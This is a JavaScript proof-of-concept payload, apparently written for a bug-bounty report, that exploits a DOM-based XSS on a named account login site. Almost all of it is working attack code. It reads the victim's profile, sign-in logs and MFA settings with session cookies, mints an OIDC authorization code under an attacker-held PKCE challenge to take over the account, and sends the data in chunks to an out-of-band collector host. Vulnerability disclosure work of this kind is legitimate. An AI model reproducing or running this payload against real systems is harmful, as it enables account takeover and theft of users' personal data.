// Proof-of-concept payload for the KRAFTON accounts.krafton.com toast DOM XSS (Buggy finding 11962).
// Runs in the https://accounts.krafton.com origin after the victim clicks the injected toast link.
// 1. reads the victim's account data from the first-party settings API (cookie session)
// 2. silently mints an OIDC authorization code for the victim's account and reads it same-origin
// 3. sends both to the attacker's collector
(async () => {
  const OOB = 'https://le6l4i2c4k6eboaoqeat8e4ir83xnre9s.oast.fun/';
  const lines = [];
  const pre = document.createElement('pre');
  pre.style.cssText = 'position:fixed;left:0;top:0;right:0;bottom:0;z-index:999999;margin:0;padding:14px;background:#000;color:#0f0;font:13px/1.35 monospace;white-space:pre-wrap;word-break:break-all;overflow:auto';
  document.body.appendChild(pre);
  const log = (t) => { lines.push(t); pre.textContent = lines.join('\n'); };
  log('XSS running in origin: ' + location.origin + '   (document.domain = ' + document.domain + ')');

  const get = async (p) => {
    const r = await fetch(p, { credentials: 'include' });
    return await r.text();
  };

  // --- 1. victim account data, first-party API, session cookies ---
  const profile = await get('/settings/profile');
  log('\n[GET /settings/profile]\n' + profile);
  const logs = await get('/settings/logs/sign-in');
  log('\n[GET /settings/logs/sign-in]\n' + logs.slice(0, 900));
  const mfa = await get('/settings/mfa');
  log('\n[GET /settings/mfa]\n' + mfa);

  // --- 2. mint an OIDC authorization code for the victim and read it same-origin ---
  let email = '';
  try { email = JSON.parse(profile).profile.email; } catch (e) {}
  const q = new URLSearchParams({
    client_id: '97e70a24-2216-485c-8625-cc99f62254a7',
    redirect_uri: 'https://creators.krafton.com/en-US/login-redirect',
    response_type: 'code',
    scope: 'openid mfa kcn gpp_gamelinks offline_access',
    state: 'poc11962',
    code_challenge: 'E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM', // attacker's own PKCE challenge
    code_challenge_method: 'S256',
    response_mode: 'form_post'
  });
  await fetch('/oidc/auth?' + q, { credentials: 'include' });
  const html = await get('/oidc/selector/confirm?loginBy=local&email=' + encodeURIComponent(email));
  const m = html.match(/name="code" value="([^"]+)"/);
  const code = m ? m[1] : 'NO CODE';
  log('\n[OIDC authorization code minted for the victim]\n' + code);

  // --- 3. exfiltrate to the attacker ---
  const payload = { origin: location.origin, code: code, profile: profile, mfa: mfa, signin_logs: logs };
  const b64 = btoa(unescape(encodeURIComponent(JSON.stringify(payload))));
  await fetch(OOB + 'exfil?code=' + encodeURIComponent(code) + '&email=' + encodeURIComponent(email), { mode: 'no-cors' });
  for (let i = 0; i * 1200 < b64.length; i++) {
    await fetch(OOB + 'chunk' + i + '/' + b64.slice(i * 1200, i * 1200 + 1200), { mode: 'no-cors' });
  }
  log('\n[sent to attacker collector ' + OOB + ']');
})();
